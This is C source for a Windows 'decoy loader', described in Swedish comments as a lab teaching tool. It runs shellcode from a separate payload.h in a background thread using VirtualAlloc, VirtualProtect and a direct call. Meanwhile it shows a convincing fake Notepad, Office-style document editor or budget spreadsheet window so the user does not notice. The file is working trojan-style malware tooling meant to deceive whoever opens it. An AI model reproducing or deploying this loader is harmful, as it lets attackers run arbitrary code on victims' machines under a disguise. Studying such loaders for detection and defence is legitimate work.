/*
 * decoy_loader.c – utbildningsverktyg för isolerad labb.
 *
 * Programmet visar ett vanligt fönster (skalet) medan lasten körs i en egen
 * tråd. Skalet väljs vid bygget:
 *
 *   -DDECOY_SKIN_NOTES     Anteckningar
 *   -DDECOY_SKIN_DOCUMENT  Textredigerare (Office-liknande)
 *   -DDECOY_SKIN_SHEET     Kalkylark (Office-liknande)
 *
 * Lasten kommer från payload.h. Bygg med build_loader.py.
 */
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <commctrl.h>
#include <richedit.h>
#include <string.h>
#include "payload.h"

#if defined(DECOY_SKIN_DOCUMENT)
#define SKIN 2
#elif defined(DECOY_SKIN_SHEET)
#define SKIN 3
#else
#define SKIN 1
#endif

static HINSTANCE gInstance;
static HWND gContent; /* skalets huvudkontroll: textfält, dokument eller tabell */

/* ---------- Lasten: samma fem steg som i loader.c ---------- */

static DWORD WINAPI payload_thread(LPVOID unused)
{
    (void)unused;
    void *memory = VirtualAlloc(NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!memory) {
        return 1;
    }

    CopyMemory(memory, payload, sizeof(payload));

    DWORD oldProtect;
    if (!VirtualProtect(memory, sizeof(payload), PAGE_EXECUTE_READ, &oldProtect)) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return 1;
    }

    /* Lasten anropas som en vanlig funktion. När den är klar returnerar den,
     * eller så avslutar den tråden själv. Demolasten gör det senare. */
    ((void (*)(void))memory)();

    VirtualFree(memory, 0, MEM_RELEASE);
    return 0;
}

/* ---------- Gemensamt för alla skal ---------- */

static void use_default_font(HWND control)
{
    SendMessageW(control, WM_SETFONT, (WPARAM)GetStockObject(DEFAULT_GUI_FONT), TRUE);
}

/* ---------- Skal 1: Anteckningar ---------- */
#if SKIN == 1

#define WINDOW_TITLE L"Anteckningar"
#define WINDOW_WIDTH 760
#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_WINDOW + 1))

static HWND create_content(HWND parent)
{
    HWND editor = CreateWindowExW(WS_EX_CLIENTEDGE, L"EDIT", L"",
        WS_CHILD | WS_VISIBLE | WS_VSCROLL | ES_MULTILINE | ES_AUTOVSCROLL | ES_WANTRETURN,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    use_default_font(editor);
    return editor;
}

static void create_toolbar(HWND parent) { (void)parent; }

static void layout(int width, int height)
{
    MoveWindow(gContent, 0, 0, width, height, TRUE);
}

static void on_command(WPARAM parameter) { (void)parameter; }
static void on_notify(LPARAM parameter) { (void)parameter; }

/* ---------- Skal 2: Textredigerare ---------- */
#elif SKIN == 2

#define WINDOW_TITLE L"Dokument1 – Textredigerare"
#define WINDOW_WIDTH 900
#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_BTNFACE + 1))
#define TOOLBAR_HEIGHT 32

static HWND gBold, gItalic, gUnderline;

static HWND create_content(HWND parent)
{
    /* RICHEDIT50W är en del av Windows och laddas från msftedit.dll. */
    LoadLibraryW(L"msftedit.dll");
    HWND editor = CreateWindowExW(0, L"RICHEDIT50W", L"",
        WS_CHILD | WS_VISIBLE | WS_VSCROLL | ES_MULTILINE | ES_AUTOVSCROLL | ES_WANTRETURN | ES_NOHIDESEL,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    HFONT font = CreateFontW(-15, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Calibri");
    SendMessageW(editor, WM_SETFONT, (WPARAM)font, TRUE);
    return editor;
}

static HWND toolbar_button(HWND parent, const wchar_t *text, int id)
{
    /* BS_PUSHLIKE med BS_AUTOCHECKBOX: knappen ser vanlig ut och är nedtryckt
     * när formatet är på. */
    HWND button = CreateWindowExW(0, L"BUTTON", text,
        WS_CHILD | WS_VISIBLE | WS_TABSTOP | BS_PUSHLIKE | BS_AUTOCHECKBOX,
        0, 0, 0, 0, parent, (HMENU)(INT_PTR)id, gInstance, NULL);
    use_default_font(button);
    return button;
}

static void create_toolbar(HWND parent)
{
    gBold = toolbar_button(parent, L"B", 1);
    gItalic = toolbar_button(parent, L"I", 2);
    gUnderline = toolbar_button(parent, L"U", 3);
    HWND label = CreateWindowExW(0, L"STATIC", L"Calibri   11", WS_CHILD | WS_VISIBLE,
        120, 0, 120, TOOLBAR_HEIGHT, parent, NULL, gInstance, NULL);
    use_default_font(label);
}

static void layout(int width, int height)
{
    MoveWindow(gBold, 8, 5, 28, 22, TRUE);
    MoveWindow(gItalic, 40, 5, 28, 22, TRUE);
    MoveWindow(gUnderline, 72, 5, 28, 22, TRUE);
    MoveWindow(gContent, 0, TOOLBAR_HEIGHT, width, height - TOOLBAR_HEIGHT, TRUE);
}

static void toggle_effect(int effect)
{
    CHARFORMAT2W format;
    memset(&format, 0, sizeof(format));
    format.cbSize = sizeof(format);
    SendMessageW(gContent, EM_GETCHARFORMAT, SCF_SELECTION, (LPARAM)&format);
    format.dwMask = CFM_EFFECTS;
    format.dwEffects ^= effect; /* xor växler bara den valda effekten */
    SendMessageW(gContent, EM_SETCHARFORMAT, SCF_SELECTION, (LPARAM)&format);
    SetFocus(gContent);
}

static void on_command(WPARAM parameter)
{
    switch (LOWORD(parameter)) {
    case 1: toggle_effect(CFE_BOLD); break;
    case 2: toggle_effect(CFE_ITALIC); break;
    case 3: toggle_effect(CFE_UNDERLINE); break;
    default: break;
    }
}

static void on_notify(LPARAM parameter) { (void)parameter; }

/* ---------- Skal 3: Kalkylark ---------- */
#elif SKIN == 3

#define WINDOW_TITLE L"Tabell1 – Kalkylark"
#define WINDOW_WIDTH 900
#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_BTNFACE + 1))
#define FORMULA_HEIGHT 30
#define COLUMN_COUNT 3

static HWND gNameBox, gFormula;

static HWND create_content(HWND parent)
{
    HWND list = CreateWindowExW(WS_EX_CLIENTEDGE, WC_LISTVIEWW, L"",
        WS_CHILD | WS_VISIBLE | WS_TABSTOP | LVS_REPORT | LVS_SINGLESEL | LVS_SHOWSELALWAYS,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    ListView_SetExtendedListViewStyle(list, LVS_EX_GRIDLINES | LVS_EX_FULLROWSELECT);
    use_default_font(list);

    static const wchar_t *titles[COLUMN_COUNT] = { L"Post", L"Belopp", L"Kategori" };
    static const int widths[COLUMN_COUNT] = { 260, 120, 200 };
    for (int column = 0; column < COLUMN_COUNT; column++) {
        LVCOLUMNW header;
        memset(&header, 0, sizeof(header));
        header.mask = LVCF_TEXT | LVCF_WIDTH;
        header.pszText = (LPWSTR)titles[column];
        header.cx = widths[column];
        ListView_InsertColumn(list, column, &header);
    }

    static const wchar_t *rows[][COLUMN_COUNT] = {
        { L"Hyra", L"8 500", L"Boende" },
        { L"El", L"950", L"Boende" },
        { L"Mat", L"3 200", L"Livsmedel" },
        { L"Busskort", L"870", L"Resor" },
        { L"Telefon", L"350", L"Abonnemang" },
        { L"Försäkring", L"420", L"Trygghet" },
        { L"Träning", L"299", L"Fritid" },
        { L"Sparande", L"2 000", L"Sparande" },
    };
    for (int row = 0; row < 8; row++) {
        LVITEMW item;
        memset(&item, 0, sizeof(item));
        item.mask = LVIF_TEXT;
        item.iItem = row;
        item.pszText = (LPWSTR)rows[row][0];
        ListView_InsertItem(list, &item);
        ListView_SetItemText(list, row, 1, (LPWSTR)rows[row][1]);
        ListView_SetItemText(list, row, 2, (LPWSTR)rows[row][2]);
    }
    ListView_SetItemState(list, 0, LVIS_SELECTED | LVIS_FOCUSED, LVIS_SELECTED | LVIS_FOCUSED);
    return list;
}

static void create_toolbar(HWND parent)
{
    /* Raden ovanför tabellen: namnruta och formelrad, som i ett kalkylark. */
    gNameBox = CreateWindowExW(WS_EX_CLIENTEDGE, L"STATIC", L"A1", WS_CHILD | WS_VISIBLE | SS_CENTER,
        8, 3, 44, FORMULA_HEIGHT - 6, parent, NULL, gInstance, NULL);
    gFormula = CreateWindowExW(WS_EX_CLIENTEDGE, L"EDIT", L"Hyra",
        WS_CHILD | WS_VISIBLE | ES_READONLY | ES_AUTOHSCROLL,
        60, 3, 500, FORMULA_HEIGHT - 6, parent, NULL, gInstance, NULL);
    use_default_font(gNameBox);
    use_default_font(gFormula);
}

static void layout(int width, int height)
{
    MoveWindow(gFormula, 60, 3, width - 68, FORMULA_HEIGHT - 6, TRUE);
    MoveWindow(gContent, 0, FORMULA_HEIGHT, width, height - FORMULA_HEIGHT, TRUE);
}

static void on_command(WPARAM parameter) { (void)parameter; }

static void on_notify(LPARAM parameter)
{
    NMLISTVIEW *change = (NMLISTVIEW *)parameter;
    if (change->hdr.hwndFrom != gContent || change->hdr.code != LVN_ITEMCHANGED) {
        return;
    }
    if (!(change->uChanged & LVIF_STATE) || !(change->uNewState & LVIS_SELECTED)) {
        return;
    }

    /* Formelraden visar den valda radens första cell. */
    wchar_t text[64];
    wchar_t name[3] = { L'A', (wchar_t)(L'0' + change->iItem + 1), L'\0' };
    ListView_GetItemText(gContent, change->iItem, 0, text, 64);
    SetWindowTextW(gNameBox, name);
    SetWindowTextW(gFormula, text);
}

#endif

/* ---------- Fönstret och programstart ---------- */

static LRESULT CALLBACK window_proc(HWND window, UINT message, WPARAM parameter, LPARAM info)
{
    switch (message) {
    case WM_CREATE:
        gContent = create_content(window);
        create_toolbar(window);
        return 0;
    case WM_SIZE:
        if (parameter != SIZE_MINIMIZED) {
            layout(LOWORD(info), HIWORD(info));
        }
        return 0;
    case WM_COMMAND:
        on_command(parameter);
        break;
    case WM_NOTIFY:
        on_notify(info);
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    default:
        break;
    }
    return DefWindowProcW(window, message, parameter, info);
}

int WINAPI WinMain(HINSTANCE instance, HINSTANCE previous, LPSTR command_line, int show)
{
    (void)previous;
    (void)command_line;
    gInstance = instance;

    /* Lasten startar först, i bakgrunden. Fönstret behöver inte vänta på den. */
    HANDLE thread = CreateThread(NULL, 0, payload_thread, NULL, 0, NULL);

    INITCOMMONCONTROLSEX controls;
    controls.dwSize = sizeof(controls);
    controls.dwICC = ICC_LISTVIEW_CLASSES;
    InitCommonControlsEx(&controls);

    WNDCLASSW window_class;
    memset(&window_class, 0, sizeof(window_class));
    window_class.lpfnWndProc = window_proc;
    window_class.hInstance = instance;
    window_class.hCursor = LoadCursorW(NULL, IDC_ARROW);
    window_class.hIcon = LoadIconW(instance, MAKEINTRESOURCEW(1)); /* ikonen från resursfilen, om någon */
    window_class.hbrBackground = WINDOW_BACKGROUND;
    window_class.lpszClassName = L"DecoyLoaderWindow";
    RegisterClassW(&window_class);

    HWND window = CreateWindowExW(0, window_class.lpszClassName, WINDOW_TITLE,
        WS_OVERLAPPEDWINDOW, CW_USEDEFAULT, CW_USEDEFAULT, WINDOW_WIDTH, 600,
        NULL, NULL, instance, NULL);
    if (!window) {
        return 1;
    }
    ShowWindow(window, show);

    MSG message;
    while (GetMessageW(&message, NULL, 0, 0) > 0) {
        TranslateMessage(&message);
        DispatchMessageW(&message);
    }

    if (thread) {
        CloseHandle(thread);
    }
    return 0;
}
